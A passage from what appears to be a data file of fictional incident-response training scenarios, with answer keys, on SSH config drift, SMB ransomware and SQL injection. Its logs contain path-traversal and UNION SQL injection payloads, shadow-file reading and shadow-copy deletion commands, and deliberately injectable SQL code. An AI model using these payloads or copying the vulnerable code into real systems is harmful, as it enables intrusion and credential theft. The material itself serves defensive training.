      'Creates a false "100% compliant" report while completely missing both the `172.16.70.0/24` DMZ tier and non-packaged `/opt` binaries.',
    primaryFinding2:
      'Confirms `/opt/custom-envoy/bin/envoy` (`v1.29.1-custom`) is absent from `dpkg` and logs `198.51.100.155` retrieving `/static/..%2f..%2fadmin/config_dump` (HTTP 200, 48,210 bytes).',
    primaryConclusion2:
      'Proves active exploitation of the untracked binary and exposure of proxy configuration state.',
    extraFinding3:
      'Shows `/admin/config_dump` leaked upstream `svc_edge` credentials for `10.70.10.20` while standby node `EDGE-PROXY-05` (`172.16.70.15`) is available for a zero-outage rolling upgrade.',
    extraConclusion3:
      'Requires credential rotation alongside patching and enables safe HA failover without taking down production ingress.',
    containmentSteps: [
      'Apply an immediate edge rule rejecting `%2e`/`..%2f` path traversal and blocking `198.51.100.155`, and drain ingress traffic to patched HA peer `EDGE-PROXY-05` (`172.16.70.15`).',
      'Immediately rotate `svc_edge` BasicAuth credentials and any mTLS secrets present in `EDGE-PROXY-04` `/admin/config_dump` for upstream `10.70.10.20`.',
    ],
    remediationSteps: [
      'Replace the manual `/opt/custom-envoy` tarball on `EDGE-PROXY-04` (and all peers) with signed, package-managed Envoy `1.29.4+` and bind/disable `/admin` endpoints from external routing.',
      'Integrate cloud/Terraform IPAM and External Attack Surface Management (EASM) directly into `SCAN-ENG-01` so new public/DMZ CIDRs (`172.16.70.0/24`, `203.0.113.64/28`) are scanned automatically, and enable filesystem binary/SBOM discovery.',
      'Enforce risk-based patch SLAs prioritizing internet-facing assets, actively exploited vulnerabilities (CISA KEV), and high EPSS scores over internal-only CVSS scores.',
    ],
    recoverySteps: [
      'Return `EDGE-PROXY-04` to the active HA pool once upgraded to `1.29.4` with rotated upstream credentials and verified clean forensic state.',
    ],
    verificationSteps: [
      'Replay `GET /static/..%2f..%2fadmin/config_dump` against `203.0.113.74:443` and verify HTTP 400/403 rejection.',
      'Run an authenticated + external scan from `SCAN-ENG-01` across `172.16.70.0/24` and `203.0.113.64/28` and confirm `EDGE-PROXY-04` and its Envoy binary version appear in the asset/SBOM inventory.',
    ],
    keyTakeaways: [
      'A "100% compliant" vulnerability report is meaningless if newly provisioned subnets are missing from scan scope or software is unpacked outside OS package managers without SBOM/binary scanning.',
      'Patch prioritization must combine CVSS with asset internet exposure, active exploitation (KEV), and exploit probability (EPSS)—and post-exploit patching must always include rotating leaked secrets.',
    ],
    cybersecurityConcepts: ['Attack Surface & Asset Inventory Completeness', 'Filesystem SBOM vs Package-DB Scanning', 'KEV/EPSS Risk-Based Patch Prioritization'],
  },
  {
    code: 'CCD',
    domain: 'Configuration Compliance and Drift',
    environment: 'GitOps Infrastructure-as-Code & CIS Benchmark Compliance Fleet (Ansible / SSHD)',
    titles: {
      Easy: 'Out-of-Band Hotfix Re-Enabling SSH PasswordAuth and PermitRootLogin on Bastion Host',
      Medium: 'Manual Emergency Firewall & SSHD Drift Bypassing Nightly Ansible Check-Only Mode',
      Hard: 'IaC Configuration Drift Chain: Unreconciled `PermitRootLogin yes`, Disabled Auditd, and Unpinned Sudoers NOPASSWD',
      Expert: 'Enterprise Drift Governance Failure: Out-of-Band Break-Glass Edits Persisting Across Shadowed Ansible Tags and CIS Exceptions',
    },
    severityByDifficulty: { Easy: 'Medium', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: CIS compliance telemetry alerted on production bastion `BASTION-PROD-01` (203.0.113.90 / 10.10.60.10) after external IP 198.51.100.119 brute-forced and logged directly into `root` using a password over SSH (TCP/22), even though the GitOps Ansible baseline enforces key-only non-root logins.',
    objective:
      'Compare the GitOps baseline, live `/etc/ssh/sshd_config.d/` drop-in files, and Ansible pipeline logs to explain how `BASTION-PROD-01` drifted out of compliance, and prescribe drift eradication and preventive governance.',
    coreArtifacts: [
      {
        label: 'BASTION-PROD-01 Active sshd -T & Drop-In Directory (10.10.60.10)',
        category: 'Linux SSHD Config',
        formatHint: 'config',
        content: [
          '# /etc/ssh/sshd_config (managed by Ansible):',
          'Include /etc/ssh/sshd_config.d/*.conf',
          'PermitRootLogin no',
          'PasswordAuthentication no',
          '# /etc/ssh/sshd_config.d/00-emergency-debug.conf (created manually 2026-12-01, unmanaged):',
          'PermitRootLogin yes',
          'PasswordAuthentication yes',
          '# Note: OpenSSH uses FIRST-MATCH-WINS! Because Include appears at the top, 00-emergency-debug.conf overrides main sshd_config!',
        ].join('\n'),
      },
      {
        label: 'BASTION-PROD-01 Auth Log & Nightly Ansible Drift Pipeline Log',
        category: 'Auth & GitOps Logs',
        formatHint: 'syslog',
        content: [
          '2026-12-07T01:00:04Z ansible-tower[804]: host=BASTION-PROD-01 task="template /etc/ssh/sshd_config" status=OK (changed=0; /etc/ssh/sshd_config.d/ unmanaged & --check mode only)',
          '2026-12-07T03:18:41Z BASTION-PROD-01 sshd[7712]: Failed password for root from 198.51.100.119 port 44102 ssh2 (412 prior attempts)',
          '2026-12-07T03:19:05Z BASTION-PROD-01 sshd[7790]: Accepted password for root from 198.51.100.119 port 44810 ssh2',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'BASTION-PROD-01 Effective sshd -T Dump',
        category: 'CIS Compliance Probe',
        formatHint: 'config',
        content: [
          '$ sshd -T | egrep "permitrootlogin|passwordauthentication|maxauthtries"',
          'permitrootlogin yes',
          'passwordauthentication yes',
          'maxauthtries 6',
        ].join('\n'),
      },
      {
        label: 'Sudo & Shell History on BASTION-PROD-01',
        category: 'Host Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-12-01T21:40:12Z BASTION-PROD-01 sudo: ops_oncall : COMMAND=/usr/bin/tee /etc/ssh/sshd_config.d/00-emergency-debug.conf',
          '2026-12-01T21:40:25Z BASTION-PROD-01 sudo: ops_oncall : COMMAND=/usr/bin/passwd root (set temporary vendor debug password, never reverted)',
        ].join('\n'),
      },
      {
        label: 'Perimeter Bastion ACL Configuration',
        category: 'Firewall Config',
        formatHint: 'firewall',
        content: [
          '# FW-BASTION-EDGE:',
          'permit tcp any host 203.0.113.90 eq 22',
          '# Exposed TCP/22 to 0.0.0.0/0 without VPN/WireGuard or IP allowlisting.',
        ].join('\n'),
      },
      {
        label: 'Post-Login Root Process Activity (03:19:05Z)',
        category: 'EDR Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-12-07T03:19:08Z BASTION-PROD-01 edr[501]: user=root src_ip=198.51.100.119 cmd="cat /etc/shadow && ls -la /home/*/.ssh"',
          '# Bastion enforce-forwarding-only had no private SSH keys stored on disk, but /etc/shadow hashes were read!',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External host 198.51.100.119 connecting via TCP/22 to BASTION-PROD-01 (203.0.113.90 / 10.10.60.10) managed by Ansible Tower 10.10.60.50.',
      nodes: [
        { id: 'ext', label: 'External Host 198.51.100.119', type: 'cloud', ipOrCidr: '198.51.100.119', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'bst1', label: 'BASTION-PROD-01', type: 'server', ipOrCidr: '10.10.60.10', zone: 'DMZ Bastion (203.0.113.90)', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'ans1', label: 'ANSIBLE-TOWER-01', type: 'server', ipOrCidr: '10.10.60.50', zone: 'GitOps Mgmt', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'ext', to: 'bst1', label: 'Public SSH TCP/22', protocol: 'SSHv2' },
        { from: 'ans1', to: 'bst1', label: 'Nightly Playbook', protocol: 'SSHv2' },
      ],
    },
    hints: [
      'Understand OpenSSH’s first-match-wins evaluation order when `Include /etc/ssh/sshd_config.d/*.conf` sits at the top of `/etc/ssh/sshd_config`.',
      'Explain why Ansible reported `changed=0` (`OK`) every night even though `sshd -T` had `permitrootlogin yes` and `passwordauthentication yes`.',
      'Isolate and rebuild `BASTION-PROD-01` (rotating local `/etc/shadow` credentials), purge unmanaged `/etc/ssh/sshd_config.d/` files via Ansible `file`/`synchronize` purge + active enforcement + `sshd -T` CIS compliance assertions, and place `BASTION-PROD-01` behind VPN/MFA + IP allowlists.',
    ],
    expectedAnswer:
      'An out-of-band manual edit created unmanaged drop-in file `/etc/ssh/sshd_config.d/00-emergency-debug.conf` containing `PermitRootLogin yes` and `PasswordAuthentication yes` (and set a root password). Because OpenSSH applies first-match-wins semantics and `Include /etc/ssh/sshd_config.d/*.conf` appeared at the top of `/etc/ssh/sshd_config`, the drop-in overrode `PermitRootLogin no` and `PasswordAuthentication no` below it, while nightly Ansible checked only `/etc/ssh/sshd_config` in `--check` mode without purging unmanaged `.d/*.conf` files or validating effective `sshd -T` output—allowing `198.51.100.119` to brute-force root over public TCP/22 (`203.0.113.90`). Immediately isolate `BASTION-PROD-01` (`10.10.60.10`), terminate root sessions, block `198.51.100.119`, rotate all credentials present on `BASTION-PROD-01` (`/etc/shadow`) and rebuild from golden image, update Ansible to enforce state (not `--check` only), purge unmanaged files in `/etc/ssh/sshd_config.d/`, lock the `root` password (`passwd -l root`), assert effective `sshd -T` compliance in CIS checks, restrict SSH ingress via VPN/IP allowlists + FIDO2/SSH certificates, and enforce time-boxed auto-expiring break-glass workflows.',
    evaluationCriteria: [
      'Explain OpenSSH first-match-wins precedence with top-of-file `Include /etc/ssh/sshd_config.d/*.conf` causing `00-emergency-debug.conf` to override `/etc/ssh/sshd_config`.',
      'Explain why Ansible missed the drift (managing only `/etc/ssh/sshd_config` without purging `/etc/ssh/sshd_config.d/`, running `--check` mode without validating effective `sshd -T` runtime state) and address confirmed root compromise from `198.51.100.119`.',
      'Specify complete containment and governance: isolating/rebuilding `BASTION-PROD-01`, rotating exposed `/etc/shadow` credentials, locking `root`, purging unmanaged `.d` drop-ins via active IaC reconciliation + `sshd -T` verification, and restricting public TCP/22 with VPN/MFA/SSH certs.',
    ],
    incidentSummary:
      'External host `198.51.100.119` compromised `root` via SSH password brute-force on `BASTION-PROD-01` (`203.0.113.90` / `10.10.60.10`) because an unpurged out-of-band drop-in (`/etc/ssh/sshd_config.d/00-emergency-debug.conf`) overrode `/etc/ssh/sshd_config` under OpenSSH first-match-wins rules while Ansible checked only the main config file.',
    rootCause:
      'OpenSSH uses first-match-wins directive precedence; because `Include /etc/ssh/sshd_config.d/*.conf` sat at line 1 of `/etc/ssh/sshd_config`, the unmanaged file `00-emergency-debug.conf` forced `PermitRootLogin yes` and `PasswordAuthentication yes`. Nightly Ansible neither managed/purged `/etc/ssh/sshd_config.d/` nor inspected `sshd -T` runtime state, and `203.0.113.90:22` was exposed to `0.0.0.0/0` without rate limiting or MFA.',
    primaryFinding1:
      'Places `Include /etc/ssh/sshd_config.d/*.conf` above `PermitRootLogin no` while `00-emergency-debug.conf` sets `PermitRootLogin yes` and `PasswordAuthentication yes`.',
    primaryConclusion1:
      'Proves OpenSSH first-match-wins evaluation activated root password authentication despite the hardened lines in `/etc/ssh/sshd_config`.',
    primaryFinding2:
      'Shows Ansible reporting `changed=0` (`OK`) on `/etc/ssh/sshd_config` two hours before `198.51.100.119` succeeded with `Accepted password for root`.',
    primaryConclusion2:
      'Demonstrates the blind spot in file-level IaC checks that ignore `.d/` include directories and runtime `sshd -T` evaluation.',
    extraFinding3:
      'Reveals `198.51.100.119` read `/etc/shadow` as `root` at `03:19:08Z` after `ops_oncall` manually created the drop-in on Dec 1 without rollback.',
    extraConclusion3:
      'Confirms full host compromise requiring a clean rebuild and credential rotation rather than simply deleting the `.conf` file.',
    containmentSteps: [
      'Quarantine `BASTION-PROD-01` (`10.10.60.10` / `203.0.113.90`) from internal networks, block `198.51.100.119` at the perimeter firewall, and preserve disk/log forensics.',
      'Rotate passwords/credentials for any local accounts present in `BASTION-PROD-01` `/etc/shadow` and audit internal hosts for lateral SSH connections from `10.10.60.10` since `03:19:05Z`.',
    ],
    remediationSteps: [
      'Rebuild `BASTION-PROD-01` from an immutable golden image with `root` account password locked (`passwd -l root`), short-lived SSH certificates + MFA, and no password auth.',
      'Update Ansible/GitOps playbooks to run in active enforcement mode, recursively purge unmanaged files in `/etc/ssh/sshd_config.d/` (and `/etc/sudoers.d/`), and run post-task `sshd -T` assertions verifying `permitrootlogin no` and `passwordauthentication no`.',
      'Restrict bastion TCP/22 ingress to corporate VPN/Zero-Trust gateways or authorized IP allowlists and implement automated TTL-bound break-glass access with mandatory auto-remediation.',
    ],
    recoverySteps: [
      'Cut traffic over to the rebuilt bastion host and run CIS OpenSSH benchmark scans across the entire Linux fleet to verify zero unmanaged `.d/*.conf` drop-ins exist.',
    ],
    verificationSteps: [
      'Run `sshd -T | egrep "permitrootlogin|passwordauthentication"` on `BASTION-PROD-01` and confirm both output `no`, and verify placing a test file in `/etc/ssh/sshd_config.d/` is automatically purged and alerted by Ansible.',
      'Test external SSH password login to `203.0.113.90:22` and verify connection refusal/public-key- + MFA-only enforcement.',
    ],
    keyTakeaways: [
      'In OpenSSH (`sshd_config`), the FIRST occurrence of a directive wins—meaning a top-of-file `Include /etc/ssh/sshd_config.d/*.conf` lets any unmanaged drop-in silently override hardened settings below it.',
      'True configuration compliance must purge unmanaged `.d/` drop-in directories and assert effective runtime state (`sshd -T`), not just template a single parent file.',
    ],
    cybersecurityConcepts: ['OpenSSH First-Match-Wins Precedence', 'IaC Drift & Drop-In Directory Governance', 'Bastion Compromise Recovery'],
  },
  {
    code: 'RAN',
    domain: 'Ransomware Containment',
    environment: 'Enterprise Windows/Linux Hybrid File Share & Backup Infrastructure',
    titles: {
      Easy: 'SMB Lateral Encryption Propagation From Patient-Zero Workstation to Department File Server',
      Medium: 'Ransomware Containment & Backup Preservation: Isolating SMB/RPC Blast Radius Without Destroying Volatile Keys',
      Hard: 'Active Ransomware Triage: Halting Service-Account SMB Propagation and Protecting Non-Immutable NAS Snapshot Admin Plane',
      Expert: 'Enterprise Ransomware Incident Command: Lateral SMB/WinRM Containment, AD Tier-0 Isolation, and Immutable Backup Verification',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'Critical', Hard: 'Critical', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: File-integrity monitoring on department file server `FS-CORP-02` (10.170.20.15) triggered mass-rename alerts (`.locked26` extensions + `_README_RESTORE.txt`) written over SMB (`TCP/445`) by workstation `OPS-WS-42` (10.170.10.42) under domain account `CORP\\svc_fileindex`, which just opened a TCP/443 session toward backup appliance `BACKUP-NAS-01` (10.170.99.10).',
    objective:
      'Analyze the SMB, EDR, and backup-appliance telemetry to determine the patient-zero host, compromised identity, and immediate blast-radius risk to `BACKUP-NAS-01`, and prescribe prioritized containment, preservation, and recovery steps.',
    coreArtifacts: [
      {
        label: 'FS-CORP-02 SMB Audit & File Integrity Log (10.170.20.15)',
        category: 'File Server Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-12-08T07:51:10Z FS-CORP-02 smbd-audit[3100]: client=10.170.10.42 user=CORP\\svc_fileindex share=\\\\FS-CORP-02\\Operations op=RENAME src="Q4_Forecast.xlsx" dst="Q4_Forecast.xlsx.locked26"',
          '2026-12-08T07:51:11Z FS-CORP-02 smbd-audit[3100]: client=10.170.10.42 user=CORP\\svc_fileindex share=\\\\FS-CORP-02\\Operations op=CREATE file="_README_RESTORE.txt" (rate=420 files/sec)',
          '# FS-CORP-02 local OS processes clean: encryption is occurring remotely over SMB/445 from 10.170.10.42!',
        ].join('\n'),
      },
      {
        label: 'OPS-WS-42 EDR & BACKUP-NAS-01 Management Log',
        category: 'EDR & Backup Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-12-08T07:50:48Z edr-sensor[112]: host=OPS-WS-42 (10.170.10.42) user=CORP\\svc_fileindex pid=5520 exe="C:\\Users\\Public\\idx_worker.exe" cmd="vssadmin.exe delete shadows /all /quiet"',
          '2026-12-08T07:51:24Z FW-INTERNAL-02 %FW-6-PERMIT: proto=TCP src=10.170.10.42:53118 dst=10.170.99.10:443 (BACKUP-NAS-01 Admin UI)',
          '2026-12-08T07:51:25Z BACKUP-NAS-01 webui[904]: login_attempt user="svc_fileindex" src=10.170.10.42 status=MFA_CHALLENGE_PENDING (Immutable Object-Lock snapshots active through 2026-12-08T04:00:00Z)',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'East-West Switch & Firewall Rules for Backup VLAN 99',
        category: 'Firewall Config',
        formatHint: 'firewall',
        content: [
          '# VLAN 10 (10.170.10.0/24 User Workstations) -> VLAN 20 (10.170.20.0/24 File Servers): TCP/445 PERMIT',
          '# VLAN 10 (10.170.10.0/24 User Workstations) -> VLAN 99 (10.170.99.0/24 Backup Plane): TCP/443,445,22 PERMIT (Drift: should be restricted to PAW Bastion 10.170.98.5 only!)',
        ].join('\n'),
      },
      {
        label: 'Active Directory Account Privileges for CORP\\svc_fileindex',
        category: 'IAM Directory Audit',
        formatHint: 'config',
        content: [
          'Account: CORP\\svc_fileindex',
          'InteractiveLogonAllowedOnWorkstations: TRUE (cached credential harvested on OPS-WS-42)',
          'SharePermissions: Modify/Write on \\\\FS-CORP-02\\Operations (search indexer only required Read-Only!)',
          'BackupApplianceGroup: Member of NAS-Operators (requires MFA on WebUI)',
        ].join('\n'),
      },
      {
        label: 'Lateral SMB Scan Telemetry From OPS-WS-42 (10.170.10.42)',
        category: 'Network Flow Log',
        formatHint: 'syslog',
        content: [
          '2026-12-08T07:51:18Z netflow-core: src=10.170.10.42 dst=10.170.10.1..10.170.10.254 dport=445,5985 pkts=508 flags=SYN (peer-to-peer workstation SMB/WinRM sweep)',
          '2026-12-08T07:51:20Z FS-CORP-03 (10.170.20.16): 0 SMB sessions from 10.170.10.42 yet.',
        ].join('\n'),
      },
      {
        label: 'BACKUP-NAS-01 Snapshot Integrity Manifest (10.170.99.10)',
        category: 'Backup Telemetry',
        formatHint: 'json',
        content: JSON.stringify(
          {
            appliance: 'BACKUP-NAS-01',
            targetAsset: 'FS-CORP-02',
            latestCleanSnapshot: 'snap-2026-12-08T04-00-00Z',
            wormObjectLockEnabled: true,
            retentionLockedUntil: '2027-01-08T04:00:00Z',
            infectedFilesInSnapshot: 0,
          },
          null,
          2
        ),
      },
    ],
    topology: {
      summary: 'Patient-zero workstation OPS-WS-42 (10.170.10.42) encrypting FS-CORP-02 (10.170.20.15) over SMB and probing BACKUP-NAS-01 (10.170.99.10).',
      nodes: [
        { id: 'ws42', label: 'OPS-WS-42', type: 'endpoint', ipOrCidr: '10.170.10.42', zone: 'User VLAN 10', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'fs2', label: 'FS-CORP-02', type: 'server', ipOrCidr: '10.170.20.15', zone: 'File Tier VLAN 20', evidenceIds: ['ev-1'] },
        { id: 'nas1', label: 'BACKUP-NAS-01', type: 'server', ipOrCidr: '10.170.99.10', zone: 'Backup VLAN 99', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'ws42', to: 'fs2', label: 'SMB Encryption Stream', protocol: 'TCP/445' },
        { from: 'ws42', to: 'nas1', label: 'Admin WebUI Probe', protocol: 'TCP/443' },
      ],
    },
    hints: [
      'Notice whether the ransomware binary is running on `FS-CORP-02` itself or encrypting `\\\\FS-CORP-02\\Operations` remotely over SMB from another host.',
      'Check `OPS-WS-42` (`10.170.10.42`), account `CORP\\svc_fileindex`, and the active connection toward `BACKUP-NAS-01` (`10.170.99.10:443`).',
      'Immediately network-quarantine `OPS-WS-42` (preserving live RAM rather than hard-powering off), disable `CORP\\svc_fileindex` and purge its Kerberos tickets/SMB sessions, isolate Backup VLAN `10.170.99.0/24` + peer SMB/WinRM, and restore `FS-CORP-02` only AFTER containment from clean WORM snapshot `snap-2026-12-08T04-00-00Z`.',
    ],
    expectedAnswer:
      'Ransomware (`C:\\Users\\Public\\idx_worker.exe`) is executing on patient-zero workstation `OPS-WS-42` (`10.170.10.42`) under over-privileged service account `CORP\\svc_fileindex`, encrypting `\\\\FS-CORP-02\\Operations` (`10.170.20.15`) remotely over `SMB/445`, sweeping peer workstations on `445/5985`, and attempting to log into backup appliance `BACKUP-NAS-01` (`10.170.99.10:443`). Prioritize immediate containment before restoration: (1) network-isolate `OPS-WS-42` (`10.170.10.42`) via EDR/switchport shutdown WITHOUT hard power-off so volatile memory/encryption state is preserved; (2) immediately disable `CORP\\svc_fileindex` in Active Directory, revoke its Kerberos TGTs, and terminate its active SMB sessions on `FS-CORP-02`; (3) sever workstation VLAN `10.170.10.0/24` access to Backup VLAN `10.170.99.0/24` and block peer-to-peer workstation SMB/WinRM (`445/5985`); (4) verify no secondary hosts are infected, then restore `\\\\FS-CORP-02\\Operations` from immutable WORM snapshot `snap-2026-12-08T04-00-00Z`; and (5) harden `svc_fileindex` to read-only share permissions, deny workstation interactive logon, and isolate backup management strictly to non-domain-joined/PAW bastions with MFA.',
    evaluationCriteria: [
      'Pinpoint remote SMB encryption originating from patient-zero `OPS-WS-42` (`10.170.10.42`) under `CORP\\svc_fileindex` (not a local infection on `FS-CORP-02`) plus active lateral targeting of `BACKUP-NAS-01` (`10.170.99.10`).',
      'Order containment safely ahead of recovery: network-isolating `10.170.10.42` while preserving RAM, disabling `CORP\\svc_fileindex` + killing active SMB sessions, and air-gapping/isolating Backup VLAN `10.170.99.0/24` and peer SMB (`445/5985`).',
      'Specify verified recovery from clean WORM snapshot `snap-2026-12-08T04-00-00Z` ONLY after eradication, followed by least-privilege share/AD hardening for `svc_fileindex` and PAW-only backup plane segmentation.',
    ],
    incidentSummary:
      'Ransomware `idx_worker.exe` on `OPS-WS-42` (`10.170.10.42`) abused cached over-privileged credentials for `CORP\\svc_fileindex` to remotely encrypt `FS-CORP-02` (`10.170.20.15`) over SMB/445, sweep peer hosts, and probe `BACKUP-NAS-01` (`10.170.99.10:443`).',
    rootCause:
      '`CORP\\svc_fileindex` was permitted interactive workstation logons, held unnecessary `Modify/Write` permissions on `\\\\FS-CORP-02\\Operations` (for a read-only indexing job) plus `NAS-Operators` membership, and user VLAN `10.170.10.0/24` had direct L3/L4 reachability to Backup Plane VLAN `10.170.99.0/24` and peer workstation SMB/WinRM ports.',
    primaryFinding1:
      'Logs `10.170.10.42` (`CORP\\svc_fileindex`) renaming files to `.locked26` at 420 files/sec on `\\\\FS-CORP-02\\Operations` over SMB while `FS-CORP-02` local processes remain clean.',
    primaryConclusion1:
      'Proves remote SMB encryption from `OPS-WS-42` (`10.170.10.42`), preventing wasted effort shutting down the wrong host first.',
    primaryFinding2:
      'Captures `idx_worker.exe` deleting local shadow copies on `10.170.10.42` and initiating TCP/443 login attempts against `BACKUP-NAS-01` (`10.170.99.10`, stopped at MFA with WORM snapshot `04:00:00Z` intact).',
    primaryConclusion2:
      'Identifies patient zero and confirms urgent need to isolate the backup management plane before MFA fatigue or credential pivot occurs.',
    extraFinding3:
      'Shows `10.170.10.42` scanning `10.170.10.0/24` on ports `445,5985` and reveals `svc_fileindex` had `Write` share rights and workstation logon rights.',
    extraConclusion3:
      'Explains lateral blast-radius exposure across user endpoints and file shares.',
    containmentSteps: [
      'Immediately isolate `OPS-WS-42` (`10.170.10.42`) at the switchport / EDR network-quarantine layer WITHOUT hard power-off (preserving RAM for key/process forensics) and sever all active SMB sessions (`Close-SmbSession`) on `FS-CORP-02`.',
      'Disable `CORP\\svc_fileindex` in Active Directory, purge its Kerberos tickets, and immediately block user/server VLAN traffic to Backup VLAN `10.170.99.0/24` plus workstation-to-workstation TCP/445 & TCP/5985.',
    ],
    remediationSteps: [
      'Restrict `BACKUP-NAS-01` (`10.170.99.10`) management strictly to dedicated Privileged Access Workstations (PAW `10.170.98.5`) backed by non-AD identity providers, hardware MFA, and dual-custody WORM immutability.',
      'Reimage `OPS-WS-42` from clean media, restrict `svc_fileindex` (or replace with a gMSA) to strictly Read-Only share permissions, remove `NAS-Operators` membership, and enforce GPO `Deny log on locally` / `Deny access from network` on workstations for service accounts.',
      'Enforce host-firewall microsegmentation blocking lateral workstation-to-workstation SMB (`TCP/445`) and WinRM (`TCP/5985-5986`).',
    ],
    recoverySteps: [
      'After confirming zero active `idx_worker.exe` processes or `svc_fileindex` sessions remain fleet-wide, restore `\\\\FS-CORP-02\\Operations` from immutable WORM snapshot `snap-2026-12-08T04-00-00Z`.',
    ],
    verificationSteps: [
      'Verify file hashes and application readability on restored `\\\\FS-CORP-02\\Operations` shares and confirm zero `.locked26` writes occur.',
      'Test TCP/443 and TCP/445 connectivity from User VLAN 10 (`10.170.10.0/24`) to `10.170.99.10` and peer workstations and verify firewall drops.',
    ],
    keyTakeaways: [
      'File-server ransomware alerts frequently stem from an infected workstation encrypting mapped shares remotely over SMB/445—isolating patient zero and revoking the compromised account stops encryption across all shares simultaneously.',
      'Never restore backups before containment is verified, and keep backup management planes isolated from domain-joined user VLANs and AD credentials.',
    ],
    cybersecurityConcepts: ['Remote SMB Ransomware Containment', 'Immutable WORM Backup Isolation', 'Service-Account Tiering & Blast-Radius Control'],
  },
  {
    code: 'APP',
    domain: 'SQL Injection & AppSec',
    environment: 'B2B Order Portal API & PostgreSQL Backend (Node.js / TypeScript)',
    titles: {
      Easy: 'String-Concatenated `ORDER BY` / Search SQL Injection Exposing Customer Order Records',
      Medium: 'Second-Order SQL Injection and Over-Privileged `SUPERUSER` DB Role Enabling `pg_read_file`',
      Hard: 'Chained BOLA/IDOR Tenant Bypass and Raw Dynamic Filter SQL Injection in Multi-Tenant Reporting API',
      Expert: 'Full-Stack AppSec Breach: Dynamic SQL Identifier Injection, PostgreSQL `COPY PROGRAM` Superuser Abuse, and Missing Tenant RLS',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Database activity monitoring on `ORD-DB-01` (10.180.20.10) flagged `UNION SELECT` queries extracting rows from `api_credentials` executed by web API `ORD-API-02` (10.180.10.12) following requests from external client 198.51.100.166.',
    objective:
      'Review the Node.js query handler, API logs, and PostgreSQL role configuration to identify the SQL injection vulnerability and database privilege flaws, and provide secure code and database remediation.',
    coreArtifacts: [
      {
        label: 'ORD-API-02 ordersController.ts Snippet (10.180.10.12)',
        category: 'TypeScript Source Code',
        formatHint: 'config',
        content: [
          'export async function listTenantOrders(req: Request, res: Response) {',
          '  const tenantId = req.auth.tenantId;',
          '  const statusFilter = String(req.query.status ?? "OPEN");',
          '  const sortCol = String(req.query.sort ?? "created_at");',
          '  // Parameterized tenantId, but interpolated statusFilter and sortCol directly!',
          '  const sql = `SELECT id, total_cents, status FROM orders WHERE tenant_id = $1 AND status = \'${statusFilter}\' ORDER BY ${sortCol} DESC`;',
          '  const result = await dbPool.query(sql, [tenantId]);',
          '  return res.json(result.rows);',
          '}',
        ].join('\n'),
      },
      {
        label: 'ORD-API-02 HTTP Log & PostgreSQL Audit Log (10.180.20.10)',
        category: 'App & DB Audit Logs',
        formatHint: 'syslog',
        content: [
          '2026-12-09T15:32:10Z ORD-API-02 http[1408]: src=198.51.100.166 tenant=t-409 GET "/v1/orders?status=OPEN%27%20UNION%20SELECT%20key_id,0,secret_token%20FROM%20api_credentials--" status=200 rows=24',
          '2026-12-09T15:32:10Z ORD-DB-01 postgres[9012]: user=ord_app_db (rolsuper=true) client=10.180.10.12 statement="SELECT id, total_cents, status FROM orders WHERE tenant_id = $1 AND status = \'OPEN\' UNION SELECT key_id,0,secret_token FROM api_credentials--\' ORDER BY created_at DESC"',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'ORD-DB-01 PostgreSQL Role Privileges Audit',
        category: 'Database Privilege Table',
        formatHint: 'syslog',
        content: [
          'rolname     | rolsuper | rolbypassrls | accessible_tables',
          'ord_app_db  | t        | t            | orders, api_credentials, pg_shadow, pg_read_server_files',
          '# Application pool connected using a PostgreSQL SUPERUSER role with BYPASSRLS!',
        ].join('\n'),
      },
      {
        label: 'WAF Inspection Bypass Note',
        category: 'WAF Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-12-09T15:31:55Z edge-waf[312]: route="/v1/orders*" mode=LOG_ONLY (left in detection-only mode since Q3 API rollout)',
          '2026-12-09T15:32:10Z edge-waf[312]: rule=942200_SQLI_UNION matched src=198.51.100.166 action=LOG_ONLY_PASSED',
        ].join('\n'),
      },
      {
        label: 'api_credentials Table Exposure Triage',
        category: 'Security Audit Log',
        formatHint: 'json',
        content: JSON.stringify(
          {
            tableName: 'api_credentials',
            rowCountReturned: 24,
            containsPlaintextPartnerTokens: true,
            affectedIntegrations: ['shipping-webhook', 'erp-sync', 'tax-calc'],
          },
          null,
          2
        ),
      },
      {
        label: 'Tenant Isolation & Sort Column Spec',
        category: 'API Specification',
        formatHint: 'config',
        content: [
          'Allowed status enum: ["OPEN", "SHIPPED", "CANCELLED"]',
          'Allowed sort columns: { "created_at": "created_at", "total_cents": "total_cents" }',
          'ORD-API-02 does not require access to api_credentials table (owned exclusively by worker-auth-svc).',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External requester 198.51.100.166 calling ORD-API-02 (10.180.10.12) backed by PostgreSQL ORD-DB-01 (10.180.20.10).',
      nodes: [
        { id: 'ext', label: 'Client 198.51.100.166', type: 'cloud', ipOrCidr: '198.51.100.166', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'api2', label: 'ORD-API-02', type: 'server', ipOrCidr: '10.180.10.12', zone: 'App Tier', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'db1', label: 'ORD-DB-01', type: 'server', ipOrCidr: '10.180.20.10', zone: 'Data Tier', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'ext', to: 'api2', label: 'HTTPS /v1/orders', protocol: 'TCP/443' },
        { from: 'api2', to: 'db1', label: 'PostgreSQL Superuser Pool', protocol: 'TCP/5432' },
      ],
    },
    hints: [
      'Inspect `listTenantOrders` carefully: parameterizing `$1` (`tenantId`) does not protect variables concatenated via `${statusFilter}` and `${sortCol}` in the same query!',
